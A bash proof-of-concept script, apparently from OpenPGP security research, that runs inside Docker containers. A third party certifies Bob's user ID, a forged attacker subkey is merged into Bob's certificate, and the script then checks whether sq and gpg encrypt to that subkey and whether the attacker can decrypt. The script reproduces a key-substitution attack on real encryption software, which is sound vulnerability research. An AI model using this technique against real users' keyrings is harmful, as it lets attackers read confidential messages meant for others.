#!/usr/bin/env bash
# E8 K6: third-party trust does NOT cover subkey bindings. Fully local (no server).
# A third-party certifier (Carol) vouches for Bob's UID; then the forged ID-35 subkey is merged.
set -uo pipefail
D="$(cd "$(dirname "$0")" && pwd)"
E="$D/../sequoia/e2-export"; SQBIN="$D/../sequoia/sq/bin"
BOB=A7445DF5B00CF4D42E02A94F645FDC053BE800AF

echo "========== K6 sq (sq pki vouch + link authorize) =========="
docker run --rm -v "$SQBIN":/sqbin:ro -v "$E":/e:ro pqopenpgp-seq-runtime bash -c '
SQ=/sqbin/sq; BOB='"$BOB"'; W=$(mktemp -d); export SEQUOIA_HOME=$W
$SQ --time 20260101T000000Z key generate --own-key --without-password --userid "Carol <carol@example.org>" --output $W/carol.key --rev-cert $W/carol.rev >/dev/null 2>&1
$SQ key delete --cert-file $W/carol.key --output $W/carol.pub >/dev/null 2>&1
CAROL=$($SQ inspect $W/carol.key 2>/dev/null | awk "/Fingerprint/{print \$2; exit}")
$SQ pki vouch add --time 20260102T000000Z --certifier-file $W/carol.key --cert-file /e/bob-genuine.pub.asc --userid "Bob <bob@example.org>" --output $W/bob-certified.pub >/dev/null 2>&1
$SQ cert import $W/bob-certified.pub $W/carol.pub >/dev/null 2>&1
$SQ --time 20260102T000000Z pki link authorize --amount 120 --depth 1 --unconstrained --cert $CAROL --all >/dev/null 2>&1
echo "BEFORE merge:"; $SQ pki authenticate --cert $BOB --userid "Bob <bob@example.org>" 2>&1 | grep -E "✓|✗"
$SQ cert import /e/forged-update.pub.asc >/dev/null 2>&1
echo "AFTER merge of forged subkey:"; $SQ pki authenticate --cert $BOB --userid "Bob <bob@example.org>" 2>&1 | grep -E "✓|✗"
echo hi > $W/m.txt
$SQ --time 20260401T000000Z encrypt --without-signature --for-email bob@example.org --output $W/c.pgp $W/m.txt >/dev/null 2>&1
echo "PKESKs (E38387DDA784B9FD=genuine, 95CC8097ECCAF370=attacker):"; $SQ packet dump $W/c.pgp 2>&1 | grep Recipient
echo "attacker decrypt:"; $SQ --home none decrypt --recipient-file /e/attacker.sec.asc $W/c.pgp 2>&1 | grep -ivE "^$|Encrypted|signature"'

echo "========== K6 gpg (--quick-lsign-key + ownertrust) =========="
docker run --rm -v "$D/../gnupg25":/work:ro -v "$E":/e:ro pqopenpgp-gnupg-runtime bash -c '
export PATH=/work/prefix/bin:$PATH LD_LIBRARY_PATH=/work/prefix/lib
export GNUPGHOME=$(mktemp -d); chmod 700 $GNUPGHOME
Gp() { gpg --allow-9980 --batch --pinentry-mode loopback --passphrase "" --faked-system-time 20260401T000000 "$@"; }
BOB='"$BOB"'
Gp --quick-gen-key "Carol <carol@example.org>" ed25519 cert,sign never >/dev/null 2>&1
CAROL=$(Gp --list-keys --with-colons carol@example.org 2>/dev/null | awk -F: "/^fpr/{print \$10; exit}")
Gp --import /e/bob-genuine.pub.asc >/dev/null 2>&1
Gp --default-key $CAROL --quick-lsign-key $BOB >/dev/null 2>&1
echo "$CAROL:6:" | Gp --import-ownertrust 2>/dev/null; Gp --check-trustdb >/dev/null 2>&1
echo "BEFORE merge validity:"; Gp --list-keys --with-colons $BOB 2>/dev/null | awk -F: "/^(uid|sub):/{print \$1\" val=\"\$2\" \"\$5}"
Gp --import /e/forged-update.pub.asc >/dev/null 2>&1; Gp --check-trustdb >/dev/null 2>&1
echo "AFTER merge validity:";  Gp --list-keys --with-colons $BOB 2>/dev/null | awk -F: "/^(uid|sub):/{print \$1\" val=\"\$2\" \"\$5}"
echo hi > $GNUPGHOME/m.txt
Gp --yes -o $GNUPGHOME/c.gpg -e -r bob@example.org $GNUPGHOME/m.txt >/dev/null 2>&1 && \
  echo "chosen subkey:" && Gp --list-packets $GNUPGHOME/c.gpg 2>/dev/null | grep -iE "keyid"'
